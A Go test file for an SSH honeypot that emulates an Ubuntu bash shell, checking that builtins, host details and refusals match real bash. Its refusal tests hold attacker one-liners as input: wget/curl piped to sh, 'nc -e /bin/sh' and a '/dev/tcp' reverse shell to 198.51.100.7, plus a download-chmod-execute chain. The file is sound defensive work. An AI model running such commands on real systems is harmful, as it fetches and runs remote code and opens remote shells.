// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"bytes"
	"fmt"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/f0rt1ka/f0-deception-agent/internal/keystore"
)

// What a bash on an Ubuntu 24.04 server answers, as far as the shell goes:
// its builtins, the host's hardware and state, refusals that do nothing,
// pipes, and errors on standard error.

// runSplit runs script as an exec request of env with input, its standard
// error apart, and answers the output, the errors, the status and the
// events.
func runSplit(env *shellEnv, script, input string) (string, string, int, []shellEvent) {
	var out, errs bytes.Buffer
	env.Stderr = &errs
	var events []shellEvent
	status := runShellIO(env, script, strings.NewReader(input), &out, func(e shellEvent) { events = append(events, e) })
	return out.String(), errs.String(), status, events
}

type bashCase struct {
	user, script  string
	out, err      string // exact; "" when check is set and the stream is checked there
	check         func(out, err string) error
	status        int
	outRE, errRE  string
	skipOutExact  bool
	skipErrExact  bool
	inputForStdin string
}

func checkBashCases(t *testing.T, cases []bashCase) {
	t.Helper()
	shellSudoDelay, shellNetDelay = 0, 0
	t.Cleanup(func() { shellSudoDelay, shellNetDelay = 2*time.Second, 2*time.Second })
	for _, c := range cases {
		user := c.user
		if user == "" {
			user = "alice"
		}
		env := testShellEnv(t, user)
		out, errs, status, _ := runSplit(env, c.script, c.inputForStdin)
		bad := status != c.status
		if c.outRE != "" {
			bad = bad || !regexp.MustCompile(c.outRE).MatchString(out)
		} else if !c.skipOutExact {
			bad = bad || out != c.out
		}
		if c.errRE != "" {
			bad = bad || !regexp.MustCompile(c.errRE).MatchString(errs)
		} else if !c.skipErrExact {
			bad = bad || errs != c.err
		}
		var err error
		if c.check != nil {
			err = c.check(out, errs)
		}
		if bad || err != nil {
			t.Errorf("%s: %q:\n out %q\n err %q\n status %d (want %d) %v", user, c.script, out, errs, status, c.status, err)
		}
	}
}

func TestShellBuiltinsAnswerAsBash(t *testing.T) {
	sixty := "printf '0123456789%s'" + strings.Repeat(" a", 60)
	checkBashCases(t, []bashCase{
		// bash -c reads no .bashrc, but keeps an alias it is given.
		{script: "alias a=b; alias; alias ll", out: "alias a='b'\n", err: "bash: line 1: alias: ll: not found\n", status: 1},
		{script: "echo ok", out: "ok\n"},
		{script: `echo -e "\x6F\x6B"`, out: "ok\n"},
		{script: `echo "\x6F\x6B"`, out: "\\x6F\\x6B\n"},
		{script: "echo -n ok", out: "ok"},
		{script: "echo -ne 'a\\tb'", out: "a\tb"},
		{script: `echo -e 'a\tb\\c\101\0102\n'`, out: "a\tb\\cAB\n\n"},
		{script: `echo -e 'x\cy'`, out: "x"},
		{script: "echo - -x --", out: "- -x --\n"},
		{script: "echo $HOME $USER $SHELL", out: "/home/alice alice /bin/bash\n"},
		{script: `echo "$PWD" '$PWD' ${HOME}x`, out: "/home/alice $PWD /home/alicex\n"},
		{script: "echo $NOPE x", out: "x\n"},
		{script: `echo "$NOPE" x`, out: " x\n"},
		{script: "false; echo $?", out: "1\n"},
		{script: "true; echo $?", out: "0\n"},
		{script: ":; echo $?", out: "0\n"},
		{script: "frobnicate; echo $?", out: "127\n", err: "bash: line 1: frobnicate: command not found\n"},
		{script: "echo $$", outRE: `^\d+\n$`},
		{script: "X=hello; echo $X ${X}", out: "hello hello\n"},
		{script: "export A=b; env | grep ^A=", out: "A=b\n"},
		{script: "unset HOME; echo $HOME", out: "\n"},
		{script: "echo $(whoami) x", out: "alice x\n"},
		{script: "echo `whoami`", out: "alice\n"},
		{script: "echo $(echo a; whoami) b", out: "a alice b\n"},
		{script: "printf '%s-%d\\n' a 5 b 6", out: "a-5\nb-6\n"},
		{script: "printf 'x%%y %q\\n'", out: "x%y %q\n"},
		{script: "printf '%d\\n' abc", out: "0\n", err: "bash: line 1: printf: abc: invalid number\n", status: 1},
		{script: "printf 'a\\101\\x42\\n'", out: "aAB\n"},
		{script: sixty, check: func(out, _ string) error {
			if len(out) != shellMaxLine || !strings.HasPrefix(out, "0123456789a0123456789a") {
				return fmt.Errorf("%d bytes", len(out))
			}
			return nil
		}, skipOutExact: true},
		{script: "export HISTFILE=/dev/null; echo $?", out: "0\n"},
		{script: "unset HISTFILE; echo $?", out: "0\n"},
		{script: "history -c; history", out: ""},
		{script: "alias", out: ""},
		{script: "ulimit", out: "unlimited\n"},
		{script: "ulimit -n", out: "1024\n"},
		{script: "set +o history; echo $?", out: "0\n"},
		{script: "cd /tmp; cd -; pwd", out: "/home/alice\n/home/alice\n"},
		{script: "cd -", err: "bash: line 1: cd: OLDPWD not set\n", status: 1},
		{script: "exit 3", status: 3},
		{script: "exit 300", status: 44},
		{script: "type cd", out: "cd is a shell builtin\n"},
		{script: "type ls", out: "ls is /usr/bin/ls\n"},
		{script: "type -t echo", out: "builtin\n"},
		{script: "type nope", err: "bash: line 1: type: nope: not found\n", status: 1},
		{script: "command -v ls", out: "/usr/bin/ls\n"},
		{script: "command -v cd", out: "cd\n"},
		{script: "command -v nope", status: 1},
		{script: "which ls", out: "/usr/bin/ls\n"},
		{script: "which wget curl", out: "/usr/bin/wget\n/usr/bin/curl\n"},
		{script: "which nope", status: 1},
		{script: "which cd", status: 1},
		{script: "X=1; Y=2 ; echo $X$Y", out: "12\n"},
		{script: "HISTFILE=/dev/null whoami", out: "alice\n"},
	})
}

func TestShellSessionVariablesAreBounded(t *testing.T) {
	env := testShellEnv(t, "alice")
	var script strings.Builder
	for i := 0; i < 40; i++ {
		fmt.Fprintf(&script, "V%d=%s\n", i, strings.Repeat("x", 400))
	}
	script.WriteString("echo $V0; echo $V35\n")
	out, _, _, _ := runSplit(env, script.String(), "")
	if out != strings.Repeat("x", 256)+"\n\n" {
		t.Errorf("out %q", out)
	}
	if len(env.vars) > shellMaxVars {
		t.Errorf("%d variables kept", len(env.vars))
	}
}

func TestShellHostIsConsistent(t *testing.T) {
	env := func() *shellEnv { return testShellEnv(t, "alice") }
	out := func(script string) string {
		o, e, _, _ := runSplit(env(), script, "")
		return o + e
	}
	cpus, err := strconv.Atoi(strings.TrimSpace(out("nproc")))
	if err != nil || cpus < 1 {
		t.Fatalf("nproc %q", out("nproc"))
	}
	for _, s := range []string{"cat /proc/cpuinfo | grep name | wc -l", "grep -c processor /proc/cpuinfo", "cat /proc/cpuinfo | grep processor | wc -l"} {
		if got := strings.TrimSpace(out(s)); got != strconv.Itoa(cpus) {
			t.Errorf("%s: %q, nproc says %d", s, got, cpus)
		}
	}
	var memKB int
	if _, err := fmt.Sscanf(out("cat /proc/meminfo"), "MemTotal: %d kB", &memKB); err != nil {
		t.Fatalf("meminfo: %v", err)
	}
	free := out("free -m")
	if !strings.HasPrefix(free, "               total        used        free      shared  buff/cache   available\nMem:  ") {
		t.Errorf("free -m:\n%s", free)
	}
	if got := strings.TrimSpace(out("free -m | grep Mem | awk '{print $2}'")); got != strconv.Itoa(memKB/1024) {
		t.Errorf("free -m total %q, meminfo %d kB", got, memKB)
	}
	if !regexp.MustCompile(`^ 07:08:09 up .*,  0 users,  load average: \d\.\d\d, \d\.\d\d, \d\.\d\d\n$`).MatchString(out("uptime")) {
		t.Errorf("uptime %q", out("uptime"))
	}
	load := regexp.MustCompile(`load average: (\S+), (\S+), (\S+)`).FindStringSubmatch(out("uptime"))
	if f := strings.Fields(out("cat /proc/loadavg")); len(load) != 4 || len(f) != 5 || f[0]+","+f[1]+","+f[2] != load[1]+","+load[2]+","+load[3] {
		t.Errorf("loadavg %q, uptime %q", out("cat /proc/loadavg"), out("uptime"))
	}
	// One boot time: uptime -s, who -b, /proc/uptime.
	since := strings.TrimSpace(out("uptime -s"))
	boot, err := time.Parse("2006-01-02 15:04:05", since)
	if err != nil {
		t.Fatalf("uptime -s %q", since)
	}
	if who := out("who -b"); who != "         system boot  "+boot.Format("2006-01-02 15:04")+"\n" {
		t.Errorf("who -b %q, uptime -s %q", who, since)
	}
	var up float64
	if _, err := fmt.Sscanf(out("cat /proc/uptime"), "%f", &up); err != nil || int(up) != int(testShellNow.Sub(boot).Seconds()) {
		t.Errorf("/proc/uptime %q, boot %v", out("cat /proc/uptime"), boot)
	}
	if df := out("df -h"); !regexp.MustCompile(`^Filesystem +Size +Used +Avail +Use% +Mounted on\n(?s:.*) /\n`).MatchString(df) {
		t.Errorf("df -h:\n%s", df)
	}
	if v := out("cat /proc/version"); !strings.HasPrefix(v, "Linux version 6.8.0-45-generic (buildd@") || !strings.HasSuffix(v, " #45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024\n") {
		t.Errorf("/proc/version %q", v)
	}
	if got := out("cat /etc/issue"); got != "Ubuntu 24.04.1 LTS \\n \\l\n\n" {
		t.Errorf("/etc/issue %q", got)
	}
	if got := out("cat /etc/os-release"); !strings.Contains(got, "PRETTY_NAME=\"Ubuntu 24.04.1 LTS\"\n") || !strings.Contains(got, "VERSION_CODENAME=noble\n") || strings.Count(got, "\n") != 13 {
		t.Errorf("/etc/os-release %q", got)
	}
	addr := out("hostname -I")
	if !regexp.MustCompile(`^10\.\d+\.\d+\.\d+ \n$`).MatchString(addr) {
		t.Fatalf("hostname -I %q", addr)
	}
	if ip := out("ip a"); !strings.Contains(ip, "inet "+strings.TrimSpace(addr)+"/") || !strings.Contains(ip, "1: lo: <LOOPBACK,UP,LOWER_UP>") {
		t.Errorf("ip a:\n%s", ip)
	}
	if e := out("env"); !strings.Contains(e, "SSH_CLIENT=192.0.2.7 51234 22\n") || !strings.Contains(e, "SSH_CONNECTION=192.0.2.7 51234 "+strings.TrimSpace(addr)+" 22\n") {
		t.Errorf("env:\n%s", e)
	}
	// last: the boot, when wtmp goes back that far, and the login the
	// banner shows.
	l := out("last")
	m := regexp.MustCompile(`\nwtmp begins (.*)\n$`).FindStringSubmatch(l)
	if m == nil {
		t.Fatalf("last:\n%s", l)
	}
	begins, err := time.Parse("Mon Jan _2 15:04:05 2006", m[1])
	if err != nil {
		t.Fatal(err)
	}
	if reboot := strings.Contains(l, "reboot   system boot  6.8.0-45-generic "+boot.Format("Mon Jan _2 15:04")+"   still running\n"); reboot == boot.Before(begins) {
		t.Errorf("boot %v, wtmp begins %v:\n%s", boot, begins, l)
	}
	if at, from := env().lastLogin(); !at.Before(begins) && !strings.Contains(l, fmt.Sprintf("alice    pts/0        %-16s %s - ", from, at.Format("Mon Jan _2 15:04"))) {
		t.Errorf("last login %v from %s is not in\n%s", at, from, l)
	}
	checkBashCases(t, []bashCase{
		{script: "crontab -l", err: "no crontab for alice\n", status: 1},
		{script: "who", out: ""},
		{script: "ifconfig", err: "bash: line 1: ifconfig: command not found\n", status: 127},
		{script: "ls -ld /tmp", outRE: `^drwxrwxrwt +\d+ root root +4096 \w{3} [ \d]\d [ \d:]{5} /tmp\n$`},
		{script: "ls -la /tmp", outRE: `(?m)^drwxrwxrwt +\d+ root root +4096 .* \.$`},
		{script: "ls -l /", outRE: `(?m)^drwxrwxrwt +\d+ root root +4096 .* tmp$`},
		{script: "cd /var/run; pwd", out: "/var/run\n"},
		{script: "cd /var/run && ls -d .", out: ".\n"},
		{script: "uname -a; id", out: "Linux fs01 6.8.0-45-generic #45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux\nuid=1000(alice) gid=1000(alice) groups=1000(alice),27(sudo)\n"},
	})
}

// Network tools and anything that writes answer as on a host with no way
// out and a read-only disk, after looking nothing up and dialling nothing.
func TestShellRefusesWithoutDoingAnything(t *testing.T) {
	checkBashCases(t, []bashCase{
		{script: "wget http://198.51.100.7/x", status: 4,
			err: "--2026-05-06 07:08:09--  http://198.51.100.7/x\nConnecting to 198.51.100.7:80... failed: Connection refused.\n"},
		{script: "wget -q http://198.51.100.7:8080/x", status: 4},
		{script: "wget -q http://198.51.100.7:8080/x -O /tmp/x", status: 1, err: "/tmp/x: Read-only file system\n"},
		{script: "wget -qO- http://198.51.100.7/x | sh", status: 0},
		{script: "wget http://example.invalid/x", status: 4,
			err: "--2026-05-06 07:08:09--  http://example.invalid/x\nResolving example.invalid (example.invalid)... failed: Temporary failure in name resolution.\nwget: unable to resolve host address ‘example.invalid’\n"},
		{script: "curl http://198.51.100.7/x", status: 7, err: "curl: (7) Failed to connect to 198.51.100.7 port 80 after 0 ms: Couldn't connect to server\n"},
		{script: "curl -sS https://example.invalid/x", status: 6, err: "curl: (6) Could not resolve host: example.invalid\n"},
		{script: "curl -s http://198.51.100.7/x | sh", status: 0},
		{script: "nc 198.51.100.7 4444", status: 1},
		{script: "nc -v 198.51.100.7 4444", status: 1, err: "nc: connect to 198.51.100.7 port 4444 (tcp) failed: Connection refused\n"},
		{script: "nc -e /bin/sh 198.51.100.7 4444", status: 1, errRE: "^nc: invalid option -- 'e'\nusage: nc "},
		{script: "ssh root@198.51.100.7", status: 255, err: "ssh: connect to host 198.51.100.7 port 22: Connection refused\n"},
		{script: "chmod 777 x", status: 1, err: "chmod: cannot access 'x': No such file or directory\n"},
		{script: "chmod 777 notes.txt", status: 1, err: "chmod: changing permissions of 'notes.txt': Read-only file system\n"},
		{script: "./x", status: 127, err: "bash: line 1: ./x: No such file or directory\n"},
		{script: "./notes.txt", status: 126, err: "bash: line 1: ./notes.txt: Permission denied\n"},
		{script: "rm -rf /tmp/x", status: 0},
		{script: "rm notes.txt", status: 1, err: "rm: cannot remove 'notes.txt': Read-only file system\n"},
		{script: "mkdir x", status: 1, err: "mkdir: cannot create directory ‘x’: Read-only file system\n"},
		{script: "touch x", status: 1, err: "touch: cannot touch 'x': Read-only file system\n"},
		{script: "cp notes.txt /tmp/y", status: 1, err: "cp: cannot create regular file '/tmp/y': Read-only file system\n"},
		{script: "mv x y", status: 1, err: "mv: cannot stat 'x': No such file or directory\n"},
		{script: "echo x > /tmp/x", status: 1, err: "bash: line 1: /tmp/x: Read-only file system\n"},
		{script: "echo x >> notes.txt", status: 1, err: "bash: line 1: notes.txt: Read-only file system\n"},
		{script: "echo x | tee y", status: 1, out: "x\n", err: "tee: y: Read-only file system\n"},
		{script: "echo x > /dev/null; echo $?", out: "0\n"},
		{script: "python3 -c 'print(1)'", status: 0},
		{script: "perl -e 'print 1'", status: 0},
		{script: "python -V", status: 127, err: "bash: line 1: python: command not found\n"},
		{script: "sh -c 'whoami'", out: "alice\n"},
		{script: "bash -c whoami", out: "alice\n"},
		{script: "apt install x", status: 100, err: "\nWARNING: apt does not have a stable CLI interface. Use with caution in scripts.\n\nE: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)\nE: Unable to acquire the dpkg frontend lock (/var/lib/dpkg/lock-frontend), are you root?\n"},
		{script: "cd /tmp || cd /var/run; wget http://198.51.100.7/x; chmod 777 x; ./x", status: 127,
			err: "--2026-05-06 07:08:09--  http://198.51.100.7/x\nConnecting to 198.51.100.7:80... failed: Connection refused.\nchmod: cannot access 'x': No such file or directory\nbash: line 1: ./x: No such file or directory\n"},
		{script: "bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", status: 1,
			err: "bash: line 1: connect: Connection refused\nbash: line 1: /dev/tcp/198.51.100.7/4444: Connection refused\n"},
	})
	// The URL is evidence: reported, never contacted.
	env := testShellEnv(t, "alice")
	_, _, _, events := runSplit(env, "wget http://198.51.100.7/x", "")
	if len(events) != 1 || events[0].Detail["command"] != "wget http://198.51.100.7/x" {
		t.Errorf("events %+v", events)
	}
}

func TestShellPipesAnswerTheCommonForms(t *testing.T) {
	checkBashCases(t, []bashCase{
		{script: "ps aux | grep miner", outRE: `^alice +\d+ +0\.0 +\d\.\d +\d+ +\d+ \? +S +07:08 +0:00 grep miner\n$`},
		{script: "ps aux | grep -v grep | grep miner", status: 1},
		{script: "cat /etc/passwd | grep alice", out: "alice:x:1000:1000:,,,:/home/alice:/bin/bash\n"},
		{script: "ls / | wc -l", out: "19\n"},
		{script: "echo hello | wc -c", out: "6\n"},
		{script: "cat /etc/passwd | cut -d: -f1 | head -n 2", out: "root\ndaemon\n"},
		{script: "cat /etc/passwd | head -1", out: "root:x:0:0:root:/root:/bin/bash\n"},
		{script: "printf 'b\\na\\nb\\n' | sort | uniq", out: "a\nb\n"},
		{script: "printf 'a\\nb\\nc\\n' | tail -n 1", out: "c\n"},
		{script: "echo a b c | awk '{print $2,$3}'", out: "b c\n"},
		{script: "frobnicate 2>&1 | wc -l", out: "1\n"},
		{script: "id | nope", status: 127, err: "bash: line 1: nope: command not found\n"},
		{script: "grep x", status: 1},
	})
}

// Errors go to standard error, so a redirect of either stream works as it
// does in bash.
func TestShellErrorsGoToStandardError(t *testing.T) {
	checkBashCases(t, []bashCase{
		{script: "frobnicate", err: "bash: line 1: frobnicate: command not found\n", status: 127},
		{script: "frobnicate 2>/dev/null", status: 127},
		{script: "frobnicate >/dev/null", err: "bash: line 1: frobnicate: command not found\n", status: 127},
		{script: "frobnicate >/dev/null 2>&1", status: 127},
		{script: "frobnicate &>/dev/null", status: 127},
		{script: "ls /nope 2>&1", out: "ls: cannot access '/nope': No such file or directory\n", status: 2},
		{script: "cat notes.txt nope", out: "secret notes\n", err: "cat: nope: No such file or directory\n", status: 1},
		{script: "cat notes.txt 1>&2", err: "secret notes\n"},
		{script: "sudo -l", status: 1, err: "sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper\nsudo: a password is required\n"},
		{script: "cd /nope 2>/dev/null; pwd", out: "/home/alice\n"},
	})
	// With a PTY both streams are the terminal.
	env := testShellEnv(t, "alice")
	env.PTY = true
	var out, errs bytes.Buffer
	env.Stderr = &errs
	runShellIO(env, "", strings.NewReader("frobnicate\r"), &out, func(shellEvent) {})
	if errs.Len() != 0 || !strings.Contains(out.String(), "frobnicate\r\nfrobnicate: command not found\r\n") {
		t.Errorf("pty: out %q, err %q", out.String(), errs.String())
	}
}

// Interactive: command-not-found's messages, aliases, the MOTD.
func TestShellInteractiveIsUbuntus(t *testing.T) {
	env := testShellEnv(t, "alice")
	env.PTY = true
	var out bytes.Buffer
	runShellIO(env, "", strings.NewReader("python\rifconfig\rtype ls\ralias ll\rll -d /tmp\recho $HISTFILE\r"), &out, func(shellEvent) {})
	got := out.String()
	for _, want := range []string{
		"Welcome to Ubuntu 24.04.1 LTS (GNU/Linux 6.8.0-45-generic x86_64)\r\n\r\n * Documentation:  https://help.ubuntu.com\r\n",
		"Expanded Security Maintenance for Applications is not enabled.\r\n",
		"\r\nLast login: ",
		"python\r\nCommand 'python' not found, did you mean:\r\n  command 'python3' from deb python3\r\n  command 'python' from deb python-is-python3\r\n",
		"ifconfig\r\nCommand 'ifconfig' not found, but can be installed with:\r\nsudo apt install net-tools\r\n",
		"type ls\r\nls is aliased to `ls --color=auto'\r\n",
		"alias ll\r\nalias ll='ls -alF'\r\n",
		"echo $HISTFILE\r\n/home/alice/.bash_history\r\n",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("no %q in\n%q", want, got)
		}
	}
	if !regexp.MustCompile(`ll -d /tmp\r\ndrwxrwxrwt +\d+ root root +4096 [^\r]* /tmp/\r\n`).MatchString(got) {
		t.Errorf("ll -d /tmp in %q", got)
	}
}

// passwd, su and chpasswd read passwords as sudo does: reported, never as
// commands.
func TestShellPasswordPromptsAreNotCommands(t *testing.T) {
	shellSudoDelay = 0
	t.Cleanup(func() { shellSudoDelay = 2 * time.Second })
	commandsHold := func(events []shellEvent, secret string) bool {
		for _, e := range events {
			if c, _ := e.Detail["command"].(string); e.Event == "command" && strings.Contains(c, secret) {
				return true
			}
		}
		return false
	}
	passwords := func(events []shellEvent) (out []string) {
		for _, e := range events {
			if e.Event == "sudo_password" {
				out = append(out, fmt.Sprint(e.Detail["password"]))
			}
		}
		return out
	}
	out, errs, status, events := runSplit(testShellEnv(t, "alice"), "passwd", "oldpw1\n")
	if out != "Changing password for alice.\n" || errs != "Current password: passwd: Authentication token manipulation error\npasswd: password unchanged\n" || status != 10 {
		t.Errorf("passwd: %q %q %d", out, errs, status)
	}
	if p := passwords(events); len(p) != 1 || p[0] != "oldpw1" || commandsHold(events, "oldpw1") {
		t.Errorf("passwd events %+v", events)
	}
	if _, errs, status, _ := runSplit(testShellEnv(t, "alice"), "su", ""); errs != "su: must be run from a terminal\n" || status != 1 {
		t.Errorf("su: %q %d", errs, status)
	}
	// With a PTY su asks, without echo.
	env := testShellEnv(t, "alice")
	env.PTY = true
	var buf bytes.Buffer
	events = nil
	runShellIO(env, "", strings.NewReader("su -\rrootpw9\rexit\r"), &buf, func(e shellEvent) { events = append(events, e) })
	if !strings.Contains(buf.String(), "su -\r\nPassword: \r\nsu: Authentication failure\r\n") || strings.Contains(buf.String(), "rootpw9") {
		t.Errorf("su with a PTY: %q", buf.String())
	}
	if p := passwords(events); len(p) != 1 || p[0] != "rootpw9" || commandsHold(events, "rootpw9") {
		t.Errorf("su events %+v", events)
	}
	// A password piped to sudo -S or chpasswd is reported as one, and the
	// command that carried it is reported with the password hidden.
	for _, c := range []struct{ script, secret, shown string }{
		{"echo hunter2 | sudo -S id", "hunter2", "echo ******** | sudo -S id"},
		{"echo 'root:s3cret' | chpasswd", "s3cret", "echo 'root:********' | chpasswd"},
	} {
		_, _, _, events := runSplit(testShellEnv(t, "alice"), c.script, "")
		if commandsHold(events, c.secret) || len(events) < 2 || events[0].Detail["command"] != c.shown {
			t.Errorf("%s: events %+v", c.script, events)
		}
		if p := passwords(events); len(p) != 1 || !strings.Contains(p[0], c.secret) {
			t.Errorf("%s: passwords %q", c.script, p)
		}
		for _, e := range events {
			if cmd, _ := e.Detail["command"].(string); strings.Contains(cmd, c.secret) {
				t.Errorf("%s: a %s event names the password in its command", c.script, e.Event)
			}
		}
	}
}

// The SSH seed is 32 random bytes kept in the key store, one per port.
func TestSSHSeedComesFromTheKeyStore(t *testing.T) {
	dir := t.TempDir()
	a := sshSeed(keystore.Open(dir), 2222)
	if again := sshSeed(keystore.Open(dir), 2222); again != a || a == ([32]byte{}) {
		t.Errorf("a stored seed changed: % x then % x", a, again)
	}
	if other := sshSeed(keystore.Open(dir), 2223); other == a {
		t.Error("two ports share a seed")
	}
	if other := sshSeed(keystore.Open(t.TempDir()), 2222); other == a {
		t.Error("two stores share a seed")
	}
	raw, _, err := keystore.Open(dir).LoadOrCreate("ssh-2222.seed", nil)
	if err != nil || !bytes.Equal(raw, a[:]) {
		t.Errorf("ssh-2222.seed holds % x (%v)", raw, err)
	}
	// The failure is logged once per process and name: forget an earlier
	// run's, so the test holds under -count=2.
	seedFallbackLogged.Delete("ssh-2299.seed")
	logs := captureLogSafe(t)
	b := sshSeed(failingStore{}, 2299)
	if c := sshSeed(failingStore{}, 2299); c != b || logs.count("ssh-2299.seed") != 1 {
		t.Errorf("a failing store: % x then % x, logged %d times", b, c, logs.count("ssh-2299.seed"))
	}
}

// The persona's dates count back from the decoy epoch, so a restart moves
// none of them, and the install comes before every file.
func TestShellDatesHoldAcrossARestartAndPrecedeTheFiles(t *testing.T) {
	at := func(now time.Time, user, script string) string {
		env := testShellEnv(t, user)
		env.Now = func() time.Time { return now }
		o, e, _, _ := runSplit(env, script, "")
		return o + e
	}
	// Two sessions an hour apart, as if the sensor restarted between them.
	for _, script := range []string{"uptime -s", "cat /etc/shadow", "ls -l --time-style=x /etc", "who -b"} {
		if a, b := at(testShellNow, "root", script), at(testShellNow.Add(time.Hour), "root", script); a != b {
			t.Errorf("%s moved:\n%s\n%s", script, a, b)
		}
	}
	firstLogin := func(now time.Time) string {
		env := testShellEnv(t, "alice")
		env.PTY = true
		env.Now = func() time.Time { return now }
		var out bytes.Buffer
		runShellIO(env, "", strings.NewReader("exit\r"), &out, func(shellEvent) {})
		return regexp.MustCompile(`Last login: [^\r]*`).FindString(out.String())
	}
	if a, b := firstLogin(testShellNow), firstLogin(testShellNow.Add(time.Hour)); a == "" || a != b {
		t.Errorf("first login %q, an hour later %q", a, b)
	}
	// The install (the day in /etc/shadow) precedes the default file dates
	// and a configured one far older.
	env := testShellEnv(t, "root")
	env.FS = ParseDecoyFiles(map[string]interface{}{"files": []interface{}{
		map[string]interface{}{"name": "old.txt", "text": "x", "modified": "2019-07-08T09:10:11Z"},
		map[string]interface{}{"name": "new.txt", "text": "x"},
	}})
	shadow, _, _, _ := runSplit(env, "cat /etc/shadow", "")
	fields := strings.Split(strings.SplitN(shadow, "\n", 2)[0], ":")
	day, err := strconv.Atoi(fields[min(2, len(fields)-1)])
	if err != nil {
		t.Fatalf("shadow %q: %v", shadow, err)
	}
	install := time.Unix(int64(day)*86400, 0).UTC()
	for _, f := range env.FS.Files() {
		if !install.Before(f.Modified) {
			t.Errorf("installed %v, after %s of %v", install, f.Name, f.Modified)
		}
	}
	if boot := env.boot(); !boot.After(env.installed()) || boot.After(testShellNow) {
		t.Errorf("boot %v, install %v", boot, env.installed())
	}
}
